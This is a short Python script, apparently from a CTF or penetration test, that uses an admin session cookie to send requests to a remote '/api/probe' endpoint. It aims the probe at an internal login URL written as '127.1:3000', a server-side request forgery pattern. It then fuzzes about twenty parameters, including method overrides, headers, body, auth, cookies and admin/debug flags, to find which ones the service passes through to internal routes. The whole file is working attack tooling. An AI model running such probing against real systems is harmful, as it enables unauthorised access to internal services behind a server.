import json,time,urllib.request,urllib.error
B="http://20.207.193.56:8796"
ADMIN=open('admin_token.txt').read().strip()
def call(body, cookie=ADMIN, extra_headers=None):
    h={"Content-Type":"application/json","Cookie":"ct_session="+cookie}
    if extra_headers: h.update(extra_headers)
    req=urllib.request.Request(B+"/api/probe", data=json.dumps(body).encode(), headers=h)
    try:
        with urllib.request.urlopen(req,timeout=20) as r: return r.status,r.read().decode(errors="replace")
    except urllib.error.HTTPError as e: return e.code,e.read().decode(errors="replace")
    except Exception as e: return -1,str(e)
target="http://127.1:3000/api/login"
base={"url":target}
tests=[
 ("base",base),
 ("method POST",{"url":target,"method":"POST"}),
 ("http_method POST",{"url":target,"http_method":"POST"}),
 ("verb POST",{"url":target,"verb":"POST"}),
 ("action POST",{"url":target,"action":"POST"}),
 ("request_method POST",{"url":target,"request_method":"POST"}),
 ("X-HTTP-Method-Override hdr",{"url":target,"headers":{"X-HTTP-Method-Override":"POST"}}),
 ("headers dict",{"url":target,"headers":{"X-Test":"1"}}),
 ("header dict",{"url":target,"header":{"X-Test":"1"}}),
 ("body str",{"url":target,"body":"{}"}),
 ("data str",{"url":target,"data":"{}"}),
 ("json dict",{"url":target,"json":{}}),
 ("payload dict",{"url":target,"payload":{}}),
 ("auth",{"url":target,"auth":["a","b"]}),
 ("cookies",{"url":target,"cookies":{"a":"b"}}),
 ("admin true",{"url":target,"admin":True}),
 ("debug true",{"url":target,"debug":True}),
 ("verbose",{"url":target,"verbose":True}),
 ("full",{"url":target,"full":True}),
 ("raw",{"url":target,"raw":True}),
 ("follow_redirects",{"url":target,"allow_redirects":True}),
]
for name,body in tests:
    # only test fields not already known? just run all against login POST route via GET
    st,b=call(body)
    print(f"{name:30} -> {st} {b[:200].replace(chr(10),' ')}",flush=True)
    time.sleep(0.5)
